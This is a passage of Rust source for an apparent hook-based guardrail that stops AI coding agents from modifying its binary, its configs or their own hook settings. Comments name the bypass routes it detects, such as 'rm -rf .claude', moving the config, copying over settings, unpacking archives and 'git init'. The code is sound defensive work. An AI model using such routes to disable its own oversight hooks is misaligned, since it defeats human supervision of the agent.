//! Self-protection target paths and labels.
//!
//! [`ProtectedPaths`] is built once per [`crate::engine::Engine`] from
//! the resolved config + repo root and consulted by the engine's
//! `decide` to populate [`crate::facts::Facts::protected`]. The actual
//! `core.self_protection.*` rules live in `crate::rules::self_protection`.

use std::borrow::Cow;
use std::collections::HashSet;
use std::fs;
use std::io::Read as _;
use std::path::{Component, Path, PathBuf};

use crate::config::Config;
use crate::config::scope::{EnvLookup, SystemEnv, layout_for};
use crate::facts::path::{canonicalize, resolve_physical};
use crate::facts::shell::CASE_INSENSITIVE_FS;
use crate::facts::windows_path::operand;
use crate::facts::workdir::{self, UNREAD, Visit, VisitedCommand, expand_cwd_references};
use crate::hook_input::HookInput;
use serde_json::Value;

// A child module, to share the private types of this one.
#[path = "self_find.rs"]
mod find;
pub(crate) use find::compile_regex;

/// Categories of protected target. Paired with a path on every
/// [`crate::facts::Facts::protected`] entry so rules can produce specific reasons.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum ProtectedKind {
    Binary,
    Config,
    Plugin,
    ClaudeSettings,
    CodexSettings,
    HookScript,
    CopilotSettings,
    KiroSettings,
    PiSettings,
    OpencodeSettings,
    CursorSettings,
    ClineSettings,
    OpencodeConfig,
}

impl ProtectedKind {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Binary => "binary",
            Self::Config => "config",
            Self::Plugin => "plugin",
            Self::ClaudeSettings => "claude_settings",
            Self::CodexSettings => "codex_settings",
            Self::HookScript => "hook_script",
            Self::CopilotSettings => "copilot_settings",
            Self::KiroSettings => "kiro_settings",
            Self::PiSettings => "pi_settings",
            Self::OpencodeSettings => "opencode_settings",
            Self::CursorSettings => "cursor_settings",
            Self::ClineSettings => "cline_settings",
            Self::OpencodeConfig => "opencode_config",
        }
    }
}

/// Small, allocation-free set of protected target labels.
///
/// There are only thirteen [`ProtectedKind`] variants, so a fixed buffer is
/// simpler than pulling in a small-vector dependency for the hook hot path.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct ProtectedKinds {
    kinds: [ProtectedKind; Self::CAPACITY],
    len: usize,
    /// A command ptuf cannot tell to be read-only names a protected file.
    /// Kept apart from `kinds`, which hold what is known to be written.
    unclassified: bool,
}

impl ProtectedKinds {
    const CAPACITY: usize = 13;

    pub fn new() -> Self {
        Self::default()
    }

    pub fn push_unique(&mut self, kind: ProtectedKind) {
        if self.contains(&kind) {
            return;
        }
        if let Some(slot) = self.kinds.get_mut(self.len) {
            *slot = kind;
            self.len += 1;
        }
    }

    pub(crate) fn merge(&mut self, other: &Self) {
        for kind in other.iter() {
            self.push_unique(*kind);
        }
        self.unclassified |= other.unclassified;
    }

    pub(crate) fn set_unclassified(&mut self) {
        self.unclassified = true;
    }

    pub(crate) fn unclassified(&self) -> bool {
        self.unclassified
    }

    pub fn contains(&self, kind: &ProtectedKind) -> bool {
        self.as_slice().contains(kind)
    }

    pub fn is_empty(&self) -> bool {
        self.len == 0
    }

    pub fn iter(&self) -> impl Iterator<Item = &ProtectedKind> {
        self.as_slice().iter()
    }

    pub fn as_slice(&self) -> &[ProtectedKind] {
        &self.kinds[..self.len]
    }
}

impl Default for ProtectedKinds {
    fn default() -> Self {
        Self {
            kinds: [ProtectedKind::Binary; Self::CAPACITY],
            len: 0,
            unclassified: false,
        }
    }
}

impl From<&[ProtectedKind]> for ProtectedKinds {
    fn from(kinds: &[ProtectedKind]) -> Self {
        let mut out = Self::new();
        for kind in kinds {
            out.push_unique(*kind);
        }
        out
    }
}

/// Resolved set of paths whose modification ptuf treats as a
/// guardrail-bypass attempt.
#[derive(Debug, Clone, Default)]
pub struct ProtectedPaths {
    pub repo_root: Option<PathBuf>,
    /// Every project root covered, in each of its spellings.
    pub roots: Vec<PathBuf>,
    pub binary: Option<PathBuf>,
    pub configs: Vec<PathBuf>,
    /// Config files that would take over the project if someone created
    /// them. Only a write naming one counts, so that directories around the
    /// project stay free to be filled, moved and removed.
    pub config_slots: Vec<PathBuf>,
    pub plugins: Vec<PathBuf>,
    pub claude_settings: Vec<PathBuf>,
    pub codex_settings: Vec<PathBuf>,
    pub hook_scripts: Vec<PathBuf>,
    pub copilot_settings: Vec<PathBuf>,
    pub kiro_settings: Vec<PathBuf>,
    pub pi_settings: Vec<PathBuf>,
    pub opencode_settings: Vec<PathBuf>,
    pub cursor_settings: Vec<PathBuf>,
    pub cline_settings: Vec<PathBuf>,
    pub opencode_config: Vec<PathBuf>,
}

impl ProtectedPaths {
    /// Build the protected set from the resolved engine state.
    ///
    /// Covers `repo_root` alone; the engine, which knows the directory the
    /// hook runs in, uses [`Self::collect_around`].
    pub fn collect(repo_root: Option<&Path>, config: &Config) -> Self {
        Self::collect_with_env(repo_root, config, &SystemEnv)
    }

    /// The protected set of an agent working in `cwd`: that of `repo_root`
    /// and of every other project root its files may belong to. `cd` and
    /// `git init` both change which repository is the nearest one, so that
    /// one alone would leave the files of the others open.
    pub(crate) fn collect_around(
        repo_root: Option<&Path>,
        cwd: Option<&Path>,
        config: &Config,
        env: &dyn EnvLookup,
    ) -> Self {
        let mut out = Self::collect_with_env(repo_root, config, env);
        for root in project_roots(cwd, env) {
            if repo_root != Some(root.as_path()) {
                out.merge(Self::collect_with_env(Some(&root), config, env));
            }
        }
        out
    }

    /// Add the files `other` protects.
    fn merge(&mut self, other: Self) {
        for (paths, more) in [
            (&mut self.roots, other.roots),
            (&mut self.configs, other.configs),
            (&mut self.plugins, other.plugins),
            (&mut self.claude_settings, other.claude_settings),
            (&mut self.codex_settings, other.codex_settings),
            (&mut self.hook_scripts, other.hook_scripts),
            (&mut self.copilot_settings, other.copilot_settings),
            (&mut self.kiro_settings, other.kiro_settings),
            (&mut self.pi_settings, other.pi_settings),
            (&mut self.opencode_settings, other.opencode_settings),
            (&mut self.cursor_settings, other.cursor_settings),
            (&mut self.cline_settings, other.cline_settings),
            (&mut self.opencode_config, other.opencode_config),
        ] {
            merge_paths(paths, more);
        }
    }

    /// Hermetic variant used by tests; collapses to [`Self::collect`]
    /// in production via the [`SystemEnv`] lookup.
    pub(crate) fn collect_with_env(
        repo_root: Option<&Path>,
        config: &Config,
        env: &dyn EnvLookup,
    ) -> Self {
        let layout = layout_for(repo_root, env);
        let mut configs: Vec<PathBuf> = layout.ordered_paths();
        // Deduplicate while preserving order.
        configs.sort();
        configs.dedup();

        let mut claude_settings: Vec<PathBuf> = Vec::new();
        if let Some(root) = repo_root {
            claude_settings.push(root.join(".claude/settings.json"));
            claude_settings.push(root.join(".claude/settings.local.json"));
        }
        if let Some(home_os) = env.var_os("HOME") {
            let home = PathBuf::from(home_os);
            claude_settings.push(home.join(".claude/settings.json"));
        }
        claude_settings.sort();
        claude_settings.dedup();

        let mut codex_settings: Vec<PathBuf> = Vec::new();
        if let Some(root) = repo_root {
            codex_settings.push(root.join(".codex/config.toml"));
            codex_settings.push(root.join(".codex/hooks.json"));
        }
        if let Some(home_os) = env.var_os("HOME") {
            let home = PathBuf::from(home_os);
            codex_settings.push(home.join(".codex/config.toml"));
            codex_settings.push(home.join(".codex/hooks.json"));
        }
        codex_settings.sort();
        codex_settings.dedup();

        let mut hook_scripts = Vec::new();
        for settings_path in &claude_settings {
            let Ok(body) = fs::read_to_string(settings_path) else {
                continue;
            };
            let parsed: Value = match serde_json::from_str(&body) {
                Ok(value) => value,
                Err(_) => continue,
            };
            for command in crate::init::claude_code::pre_tool_use_commands(&parsed) {
                let Some(executable) = crate::init::command_executable(&command) else {
                    continue;
                };
                let normalized = crate::facts::path::resolve_with_env(
                    executable,
                    repo_root.or_else(|| settings_path.parent()),
                    env,
                );
                if !hook_scripts.contains(&normalized) {
                    hook_scripts.push(normalized);
                }
            }
        }
        for hooks_path in codex_settings.iter().filter(|path| {
            path.file_name()
                .and_then(|name| name.to_str())
                .is_some_and(|name| name == "hooks.json")
        }) {
            let Ok(body) = fs::read_to_string(hooks_path) else {
                continue;
            };
            let parsed: Value = match serde_json::from_str(&body) {
                Ok(value) => value,
                Err(_) => continue,
            };
            for command in crate::init::codex::pre_tool_use_commands(&parsed) {
                let Some(executable) = crate::init::command_executable(&command) else {
                    continue;
                };
                let normalized = crate::facts::path::resolve_with_env(
                    executable,
                    repo_root.or_else(|| hooks_path.parent()),
                    env,
                );
                if !hook_scripts.contains(&normalized) {
                    hook_scripts.push(normalized);
                }
            }
        }

        let mut copilot_settings: Vec<PathBuf> = Vec::new();
        if let Some(root) = repo_root {
            copilot_settings.push(root.join(".github/hooks/ptuf.json"));
            copilot_settings.push(root.join(".github/copilot/settings.json"));
            copilot_settings.push(root.join(".github/copilot/settings.local.json"));
        }
        if let Some(home) = env.var_os("HOME") {
            copilot_settings.push(PathBuf::from(home).join(".copilot/settings.json"));
        }

        for hooks_path in &copilot_settings {
            let Ok(body) = fs::read_to_string(hooks_path) else {
                continue;
            };
            let parsed: Value = match serde_json::from_str(&body) {
                Ok(v) => v,
                Err(_) => continue,
            };
            for command in crate::init::copilot::pre_tool_use_commands(&parsed) {
                let Some(executable) = crate::init::command_executable(&command) else {
                    continue;
                };
                let normalized = crate::facts::path::resolve_with_env(
                    executable,
                    repo_root.or_else(|| hooks_path.parent()),
                    env,
                );
                if !hook_scripts.contains(&normalized) {
                    hook_scripts.push(normalized);
                }
            }
        }

        let home_path = env.var_os("HOME").map(PathBuf::from);
        let kiro_settings = collect_kiro_paths(repo_root, home_path.as_deref());
        let pi_settings = collect_pi_paths(repo_root, home_path.as_deref());
        let opencode_settings = collect_opencode_paths(repo_root, home_path.as_deref(), env);
        let opencode_config = collect_opencode_config(repo_root, home_path.as_deref(), env);
        let cursor_settings = collect_cursor_paths(repo_root, home_path.as_deref());
        let cline_settings = collect_cline_paths(repo_root, home_path.as_deref());

        for hooks_path in &cursor_settings {
            let Ok(body) = fs::read_to_string(hooks_path) else {
                continue;
            };
            let Ok(parsed): Result<Value, _> = serde_json::from_str(&body) else {
                continue;
            };
            for command in crate::init::cursor::pre_tool_use_commands(&parsed) {
                let Some(executable) = crate::init::command_executable(&command) else {
                    continue;
                };
                let normalized = crate::facts::path::resolve_with_env(
                    executable,
                    repo_root.or_else(|| hooks_path.parent()),
                    env,
                );
                if !hook_scripts.contains(&normalized) {
                    hook_scripts.push(normalized);
                }
            }
        }

        for agent_path in &kiro_settings {
            // `collect_kiro_paths` enumerates via `read_dir` (plus the
            // managed `ptuf.json`, which may be absent); treat read /
            // parse failures uniformly as "skip this scope" so a TOCTOU
            // race (file removed between enumeration and now) collapses
            // into the same control flow as malformed JSON.
            let Ok(body) = fs::read_to_string(agent_path) else {
                continue;
            };
            let Ok(parsed): Result<Value, _> = serde_json::from_str(&body) else {
                continue;
            };
            // v2 profiles nest commands under `hooks.preToolUse`; v3
            // hook documents and current profiles use a `hooks` array.
            let commands = crate::init::kiro::pre_tool_use_commands(&parsed)
                .into_iter()
                .chain(crate::init::kiro_v3::pre_tool_use_commands(&parsed));
            for command in commands {
                let Some(executable) = crate::init::command_executable(&command) else {
                    continue;
                };
                let normalized = crate::facts::path::resolve_with_env(
                    executable,
                    repo_root.or_else(|| agent_path.parent()),
                    env,
                );
                if !hook_scripts.contains(&normalized) {
                    hook_scripts.push(normalized);
                }
            }
        }

        let binary = std::env::current_exe()
            .ok()
            .map(|p| canonicalize(&p).unwrap_or(p));
        let configs = target_spellings(configs);
        let plugins = target_spellings(config.plugin_paths.clone());
        let claude_settings = target_spellings(claude_settings);
        let codex_settings = target_spellings(codex_settings);
        let hook_scripts = target_spellings(hook_scripts);
        let copilot_settings = target_spellings(copilot_settings);
        let kiro_settings = target_spellings(kiro_settings);
        let pi_settings = target_spellings(pi_settings);
        let opencode_settings = target_spellings(opencode_settings);
        let cursor_settings = target_spellings(cursor_settings);
        let cline_settings = target_spellings(cline_settings);
        let opencode_config = target_spellings(opencode_config);

        Self {
            repo_root: repo_root.map(Path::to_path_buf),
            roots: target_spellings(repo_root.map(Path::to_path_buf).into_iter().collect()),
            binary,
            configs,
            config_slots: Vec::new(),
            plugins,
            claude_settings,
            codex_settings,
            hook_scripts,
            copilot_settings,
            kiro_settings,
            pi_settings,
            opencode_settings,
            cursor_settings,
            cline_settings,
            opencode_config,
        }
    }

    /// Classify a `HookInput` against the protected set, returning the
    /// matched labels. Empty set means "no self-protection match".
    ///
    /// This extracts path facts itself. The engine, which has already
    /// extracted them (and parsed the Bash command), calls
    /// [`Self::classify_input_prepared`] instead.
    pub fn classify_input(&self, input: &HookInput) -> ProtectedKinds {
        let paths = crate::facts::path::extract_all(input);
        let cwd = if self.repo_root.is_none() {
            std::env::current_dir().ok()
        } else {
            None
        };
        let base_dir = self.repo_root.as_deref().or(cwd.as_deref());
        self.classify_input_prepared(input, &paths, None, base_dir)
    }

    /// Classify `paths` (tool-input derived or engine-supplied, e.g. Bash
    /// redirect targets) and the Bash command, reusing an already-parsed
    /// Bash command (`facts.bash`) so the engine's hot path never
    /// parses the same command line twice. Pass `None` for `bash` to
    /// fall back to parsing the payload's `command` string internally.
    /// Relative paths are resolved against `base_dir`, the directory the
    /// tool runs in.
    pub(crate) fn classify_input_prepared<'a>(
        &self,
        input: &HookInput,
        paths: impl IntoIterator<Item = &'a crate::facts::path::FilePath>,
        bash: Option<&crate::facts::shell::Bash>,
        base_dir: Option<&Path>,
    ) -> ProtectedKinds {
        let mut out = ProtectedKinds::new();
        let targets = candidate_targets(input, paths, base_dir, bash);
        for cand in distinct(&targets.writes) {
            if let Some(kind) = self
                .match_candidate(cand)
                .or_else(|| self.match_nested(cand))
            {
                out.push_unique(kind);
            }
        }
        if targets.mentions.len() > MAX_MENTIONS
            || distinct(&targets.mentions).any(|cand| {
                self.match_candidate(cand).is_some() || self.match_nested(cand).is_some()
            })
        {
            out.set_unclassified();
        }
        out
    }

    fn match_candidate(&self, cand: &Candidate) -> Option<ProtectedKind> {
        match cand {
            Candidate::Exact(p) => self.match_path(p),
            Candidate::Ancestor(p) => self.match_path(p).or_else(|| self.match_descendant(p)),
            Candidate::Copied(p) => self.match_path(p).or_else(|| self.match_copied(p)),
            Candidate::Contents(dir) => self.match_contents(dir),
            // The plugin further down (deny) goes before the OpenCode config
            // right in `dir` (ask).
            Candidate::Unpacked(dir) => self
                .match_unpacked(dir)
                .or_else(|| self.match_contents(dir)),
            Candidate::Basename(name) => self.match_basename(name),
            Candidate::Suffix(tail) => self.match_suffix(tail),
            Candidate::Glob(pattern, tree) => self.match_glob(pattern, *tree),
            Candidate::Pathspec(spec, top) => self.match_pathspec(spec, top),
            Candidate::Mentioned(p) => self
                .match_path(p)
                .or_else(|| self.match_contents(p))
                .or_else(|| self.match_unpacked(p)),
            Candidate::Find(call) => self.match_find(call),
            // Only ever part of a `FindCall`.
            Candidate::IfNamed(_) => None,
        }
    }

    /// Every protected path, tagged with its kind, in `match_path` order.
    fn tagged_targets(&self) -> impl Iterator<Item = (ProtectedKind, &Path)> {
        let lists: [(ProtectedKind, &[PathBuf]); 12] = [
            (ProtectedKind::Config, &self.configs),
            (ProtectedKind::Plugin, &self.plugins),
            (ProtectedKind::ClaudeSettings, &self.claude_settings),
            (ProtectedKind::CodexSettings, &self.codex_settings),
            (ProtectedKind::CopilotSettings, &self.copilot_settings),
            (ProtectedKind::KiroSettings, &self.kiro_settings),
            (ProtectedKind::PiSettings, &self.pi_settings),
            (ProtectedKind::OpencodeSettings, &self.opencode_settings),
            (ProtectedKind::CursorSettings, &self.cursor_settings),
            (ProtectedKind::ClineSettings, &self.cline_settings),
            (ProtectedKind::HookScript, &self.hook_scripts),
            // The only kind that asks, so that it never hides one that denies.
            (ProtectedKind::OpencodeConfig, &self.opencode_config),
        ];
        self.binary
            .iter()
            .map(|b| (ProtectedKind::Binary, b.as_path()))
            .chain(
                lists
                    .into_iter()
                    .flat_map(|(kind, paths)| paths.iter().map(move |p| (kind, p.as_path()))),
            )
    }

    /// The kind of the first protected path (in `match_path` order)
    /// satisfying `pred`.
    fn find_kind(&self, mut pred: impl FnMut(&Path) -> bool) -> Option<ProtectedKind> {
        self.tagged_targets()
            .find(|(_, target)| pred(&fold_case(target, CASE_INSENSITIVE_FS)))
            .map(|(kind, _)| kind)
    }

    /// A protected path lives *under* `dir`, so removing or moving `dir`
    /// (`rm -rf .claude`, `mv ~/.config/ptuf x`) takes it along.
    fn match_descendant(&self, dir: &Path) -> Option<ProtectedKind> {
        // `/` and `$HOME` are `core.filesystem.destructive-rm`'s domain;
        // claiming them here would only shadow that rule's reason.
        let home =
            crate::facts::path::resolve_with_env("~", None, &crate::config::scope::SystemEnv);
        if dir.parent().is_none() || dir == home || climbs_out_of_dynamic(dir) {
            return None;
        }
        let dirs = distinct_spellings(dir);
        self.find_kind(|target| {
            dirs.iter()
                .any(|dir| target.starts_with(dir) && target != dir)
        })
    }

    /// A source copied as `dir` may be a directory, which then merges into
    /// `dir`: protected files directly in it, or existing ones further
    /// down, may be overwritten. A not yet existing file further down is
    /// left out, or `cp -r tpl/.github .` would match on the Copilot hook
    /// path of every repository.
    fn match_copied(&self, dir: &Path) -> Option<ProtectedKind> {
        self.match_overwritten(dir, |target, dir| {
            target.parent() == Some(dir) || (target.starts_with(dir) && target.exists())
        })
    }

    /// Files whose names ptuf cannot read are written into `dir`. Project
    /// roots and `$HOME` receive such copies all the time (`cp "$f" .`), so
    /// only directories dedicated to protected files count.
    fn match_contents(&self, dir: &Path) -> Option<ProtectedKind> {
        let kind = self.match_overwritten(dir, |target, dir| target.parent() == Some(dir))?;
        let dirs = candidate_spellings(dir);
        let shared = self.shared_dirs();
        (!shared.iter().any(|shared| dirs.contains(shared))).then_some(kind)
    }

    /// The project roots and `$HOME`, in each of their spellings, except for
    /// roots that [`holds_agent_settings`].
    fn shared_dirs(&self) -> Vec<PathBuf> {
        let home =
            crate::facts::path::resolve_with_env("~", None, &crate::config::scope::SystemEnv);
        let roots = self
            .configs
            .iter()
            .filter(|path| path.ends_with(".ptuf.yaml"))
            .filter_map(|path| path.parent())
            .chain(self.repo_root.as_deref())
            .filter(|root| !holds_agent_settings(root));
        std::iter::once(home.as_path())
            .chain(roots)
            .flat_map(candidate_spellings)
            .collect()
    }

    /// An archive unpacked into `dir` also writes its subdirectories, so
    /// existing files further down count. A directory above the repo root
    /// or `$HOME` (`tar -C ~/src`) is too wide to be aimed at them.
    fn match_unpacked(&self, dir: &Path) -> Option<ProtectedKind> {
        let kind = self.match_overwritten(dir, |target, dir| {
            target.starts_with(dir) && target.exists()
        })?;
        let dirs = candidate_spellings(dir);
        let shared = self.shared_dirs();
        let too_wide = shared.iter().any(|s| dirs.iter().any(|d| s.starts_with(d)));
        (!too_wide).then_some(kind)
    }

    /// The first protected file `pred(target, dir)` holds for, with `dir`
    /// in each of its spellings. The ptuf binary (also registered as a
    /// hook command) shares `~/.cargo/bin` and the like with every other
    /// tool, so it only counts when a copy names it.
    fn match_overwritten(
        &self,
        dir: &Path,
        pred: impl Fn(&Path, &Path) -> bool,
    ) -> Option<ProtectedKind> {
        let dirs = distinct_spellings(dir);
        self.targets_without_binary()
            .find(|(_, target)| {
                let target = fold_case(target, CASE_INSENSITIVE_FS);
                dirs.iter().any(|dir| pred(&target, dir))
            })
            .map(|(kind, _)| kind)
    }

    fn targets_without_binary(&self) -> impl Iterator<Item = (ProtectedKind, &Path)> {
        self.tagged_targets().filter(|(kind, target)| {
            *kind != ProtectedKind::Binary
                && !(*kind == ProtectedKind::HookScript
                    && target.file_stem().is_some_and(|stem| stem == "ptuf"))
        })
    }

    /// An existing protected file that `spec` singles out (`*/settings.json`).
    /// A pattern that would match any file with that extension (`*.json`)
    /// is as broad as `git checkout -- .` and does not count. Case is
    /// always ignored, as `:(icase)` asks for.
    fn match_pathspec(&self, spec: &Path, top: &Path) -> Option<ProtectedKind> {
        let text = |path: &Path| {
            path.to_string_lossy()
                .replace(std::path::MAIN_SEPARATOR, "/")
                .to_lowercase()
        };
        // `**/` also matches no directory at all.
        let specs = spellings(spec).map(|s| text(&s).replace("**/", "*"));
        let below_specs = specs.each_ref().map(|s| format!("{s}/*"));
        let matches = |path: &str| {
            specs
                .iter()
                .chain(&below_specs)
                .any(|spec| wildcard_matches(spec, path))
        };
        let tops = spellings(top);
        self.targets_without_binary()
            .find(|(_, target)| {
                let Some((top, below)) = tops
                    .iter()
                    .find_map(|top| Some((top, target.strip_prefix(top).ok()?)))
                else {
                    return false;
                };
                let mut other = top.clone();
                other.extend(below.iter().map(|_| "x"));
                if let Some(extension) = target.extension() {
                    other.set_extension(extension);
                }
                matches(&text(target)) && !matches(&text(&other)) && target.exists()
            })
            .map(|(kind, _)| kind)
    }

    fn match_suffix(&self, tail: &Path) -> Option<ProtectedKind> {
        let tail = fold_case(tail, CASE_INSENSITIVE_FS);
        self.find_kind(|target| target.ends_with(&tail))
    }

    fn match_glob(&self, pattern: &Path, tree: bool) -> Option<ProtectedKind> {
        let patterns = spellings(pattern);
        let shared = if ends_unread(pattern) {
            self.shared_dirs()
        } else {
            Vec::new()
        };
        self.tagged_targets()
            // `xargs -I% cp x/% ./%`: see `match_contents`.
            .filter(|(_, target)| {
                let target = fold_case(target, CASE_INSENSITIVE_FS);
                !shared.iter().any(|dir| target.parent() == Some(dir))
            })
            // A tree pattern for a directory above an OpenCode config also
            // takes the plugin, which denies.
            .filter(|(kind, target)| names_target(*kind, pattern, target))
            .find(|(_, target)| {
                // Folding changes what `[!C]` matches, so the pattern is
                // also tried as written.
                [false, CASE_INSENSITIVE_FS].into_iter().any(|fold| {
                    let target = fold_case(target, fold);
                    patterns
                        .iter()
                        .any(|p| path_glob_matches(&fold_case(p, fold), &target, tree))
                })
            })
            .map(|(kind, _)| kind)
    }

    /// A relative write after a `cd` ptuf could not follow (`cd $X`,
    /// `cd -`): match on the file name alone.
    fn match_basename(&self, name: &std::ffi::OsStr) -> Option<ProtectedKind> {
        let name = fold_case(Path::new(name), CASE_INSENSITIVE_FS);
        self.find_kind(|target| target.file_name() == Some(name.as_os_str()))
    }

    /// A [`NESTED_TARGETS`] file in some directory of a project, which
    /// [`Self::tagged_targets`] cannot list.
    fn match_nested(&self, cand: &Candidate) -> Option<ProtectedKind> {
        self.roots.first()?;
        let (path, is_dir) = match cand {
            Candidate::Exact(p) => (p, false),
            // A message ending in a path: `--body "see $HOME/.claude/…"`.
            Candidate::Mentioned(p)
                if self.roots.iter().any(|root| {
                    p.strip_prefix(root)
                        .is_ok_and(|rest| rest.to_string_lossy().contains(char::is_whitespace))
                }) =>
            {
                return None;
            },
            Candidate::Ancestor(p)
            | Candidate::Copied(p)
            | Candidate::Contents(p)
            | Candidate::Unpacked(p)
            | Candidate::Mentioned(p) => (p, true),
            Candidate::Suffix(tail) => {
                let tail = fold_case(tail, CASE_INSENSITIVE_FS);
                return nested_kind(|_, nested| tail.ends_with(nested));
            },
            Candidate::Glob(pattern, tree) => return self.match_nested_glob(pattern, *tree),
            // The targets at the repo root have the same file names.
            Candidate::Basename(_) => return None,
            // What the shell would match is a `Glob` as well. Git's reading
            // needs the files to be listed.
            Candidate::Pathspec(..) => return None,
            Candidate::Find(call) => return self.match_nested_find(call),
            Candidate::IfNamed(_) => return None,
        };
        // `$TMP/.claude` may be anywhere, and a lone name is too little to
        // go by: see `literal_tail`.
        let is_dir = is_dir && !path.to_string_lossy().contains(['$', '`']);
        let paths = distinct_spellings(path);
        nested_kind(|kind, nested| {
            paths.iter().any(|path| {
                strip_suffix(path, nested)
                    .or_else(|| strip_suffix(path, nested.parent().filter(|_| is_dir)?))
                    .is_some_and(|base| self.agent_may_start_in(base, kind))
            })
        })
    }

    /// Whether an agent working in a project may read its `kind` of settings
    /// from `dir`. `OpenCode` also reads those of every directory above.
    fn agent_may_start_in(&self, dir: &Path, kind: ProtectedKind) -> bool {
        self.roots.iter().any(|root| {
            let root = fold_case(root, CASE_INSENSITIVE_FS);
            dir.starts_with(&root)
                || (kind == ProtectedKind::OpencodeConfig && root.starts_with(dir))
        })
    }

    fn match_nested_glob(&self, pattern: &Path, tree: bool) -> Option<ProtectedKind> {
        // Folded and as written: see `match_glob`.
        [false, CASE_INSENSITIVE_FS].into_iter().find_map(|fold| {
            spellings(pattern).iter().find_map(|pattern| {
                let pattern = fold_case(pattern, fold);
                let (name, dir) = (pattern.file_name()?, pattern.parent()?);
                let below_repo = |dir: &Path| {
                    self.roots.iter().any(|root| {
                        let root = fold_case(root, fold);
                        let head: PathBuf =
                            dir.components().take(root.components().count()).collect();
                        path_glob_matches(&head, &root, false)
                    })
                };
                // Only OpenCode reads these: see `agent_may_start_in`.
                let above_repo = |dir: &Path| {
                    self.roots
                        .iter()
                        .any(|root| path_glob_matches(dir, &fold_case(root, fold), true))
                };
                nested_kind(|kind, nested| {
                    let Some((agent_dir, file)) = nested.parent().zip(nested.file_name()) else {
                        return false;
                    };
                    let file = Path::new(file);
                    let names_file = || {
                        glob_names(name, file)
                            && names_target(kind, &pattern, &pattern.with_file_name(file))
                    };
                    if agent_dir == Path::new("") {
                        // `xargs -I% cp x/% sub/%`: see `match_contents`.
                        return !ends_unread(&pattern)
                            && names_file()
                            && (below_repo(dir) || above_repo(dir));
                    }
                    (tree && glob_names(name, agent_dir) && below_repo(dir))
                        || (dir.file_name().is_some_and(|d| glob_names(d, agent_dir))
                            && names_file()
                            && dir.parent().is_some_and(|base| {
                                below_repo(base)
                                    || (kind == ProtectedKind::OpencodeConfig && above_repo(base))
                            }))
                })
            })
        })
    }

    /// Which protected file, if any, `candidate` names, however it is
    /// spelled and whether or not the file exists yet.
    pub(crate) fn match_path(&self, candidate: &Path) -> Option<ProtectedKind> {
        let candidates = distinct_spellings(candidate);
        self.find_kind(|target| candidates.iter().any(|c| c == target))
            .or_else(|| {
                self.config_slots
                    .iter()
                    .map(|slot| fold_case(slot, CASE_INSENSITIVE_FS))
                    .any(|slot| candidates.iter().any(|c| *c == slot))
                    .then_some(ProtectedKind::Config)
            })
    }
}

/// Files that register a hook or hold the policy of the project they are in.
const PROJECT_MARKERS: &[&str] = &[
    ".ptuf.yaml",
    ".ptuf.local.yaml",
    ".claude/settings.json",
    ".claude/settings.local.json",
    ".codex/config.toml",
    ".codex/hooks.json",
    ".github/hooks/ptuf.json",
    ".kiro/agents",
    ".kiro/hooks",
    ".pi/settings.json",
    ".pi/extensions",
    ".opencode/plugin",
    ".opencode/plugins",
    ".cursor/hooks.json",
    ".clinerules/hooks",
];

/// The directories whose project files are protected from an agent in `cwd`:
/// `CLAUDE_PROJECT_DIR`, and at or above either of the two
///
/// - every repository, not just the nearest: the agent can make a nested one,
///   or a worktree, for which the main checkout counts too;
/// - a directory holding a [`PROJECT_MARKERS`] file: its `.git` may have been
///   moved away. Below a repository, a policy file alone does not count, as
///   it is an ordinary file there (`fixtures/.ptuf.yaml`).
fn project_roots(cwd: Option<&Path>, env: &dyn EnvLookup) -> Vec<PathBuf> {
    let home = env.var_os("HOME").map(PathBuf::from);
    let project = env
        .var_os("CLAUDE_PROJECT_DIR")
        .map(PathBuf::from)
        .filter(|dir| dir.is_absolute());
    let mut roots: Vec<PathBuf> = project.iter().cloned().collect();
    for start in cwd.into_iter().chain(project.as_deref()) {
        // From the top, so that a repository is seen before what it holds.
        let mut in_repository = false;
        for dir in start.ancestors().collect::<Vec<_>>().into_iter().rev() {
            let has_git = dir.join(".git").exists();
            in_repository |= has_git;
            let was_repository = || {
                home.as_deref() != Some(dir)
                    && PROJECT_MARKERS
                        .iter()
                        .filter(|file| !in_repository || !file.starts_with(".ptuf"))
                        .any(|file| dir.join(file).exists())
            };
            if has_git || was_repository() {
                roots.push(dir.to_path_buf());
                roots.extend(main_checkout(dir));
            }
        }
    }
    roots.sort();
    roots.dedup();
    roots
}

/// More than a `.git` file naming the longest path Linux accepts needs.
const MAX_GIT_FILE_BYTES: u64 = 8192;

/// The main checkout of the worktree at `dir`, whose `.git` is a file naming
/// `<main checkout>/.git/worktrees/<name>`.
fn main_checkout(dir: &Path) -> Option<PathBuf> {
    let file = dir.join(".git");
    // Opening a FIFO would hang the hook.
    if !fs::metadata(&file).ok()?.is_file() {
        return None;
    }
    let mut body = String::new();
    fs::File::open(file)
        .and_then(|file| file.take(MAX_GIT_FILE_BYTES).read_to_string(&mut body))
        .ok()?;
    let git_dir = dir.join(body.strip_prefix("gitdir:")?.trim());
    let worktrees = git_dir.parent().filter(|d| d.ends_with(".git/worktrees"))?;
    Some(crate::facts::path::normalize_components(
        worktrees.parent()?.parent()?,
    ))
}

/// Whether `root` is a directory agents keep their settings in, which
/// `git init .claude` makes a project root without changing its purpose.
fn holds_agent_settings(root: &Path) -> bool {
    PROJECT_MARKERS.iter().any(|file| {
        Path::new(file)
            .ancestors()
            .any(|dir| dir != Path::new("") && root.ends_with(dir))
    })
}

fn merge_paths(paths: &mut Vec<PathBuf>, more: Vec<PathBuf>) {
    paths.extend(more);
    paths.sort();
    paths.dedup();
}

/// Kiro hook registration files in the repo and `$HOME` scopes: every
/// `*.json` directly under `.kiro/agents/` (v2 profiles, and v3 profiles
/// with inline hooks) and `.kiro/hooks/` (v3 standalone hook documents),
/// plus the `.kiro/hooks/ptuf.json` that `ptuf init kiro-v3` manages even
/// before it exists. Missing directories are silently skipped so the
/// protected set degrades gracefully when `ptuf init kiro` has not yet
/// been run, rather than locking unknown legacy paths.
fn collect_kiro_paths(repo_root: Option<&Path>, home: Option<&Path>) -> Vec<PathBuf> {
    let mut roots = Vec::new();

    if let Some(root) = repo_root {
        roots.push(root);
    }

    if let Some(home) = home {
        roots.push(home);
    }

    let mut paths = Vec::new();

    for root in roots {
        let hooks_dir = root.join(crate::init::kiro_v3::HOOKS_DIR);
        paths.push(hooks_dir.join(crate::init::kiro_v3::HOOK_FILE_NAME));
        for dir in [root.join(".kiro/agents"), hooks_dir] {
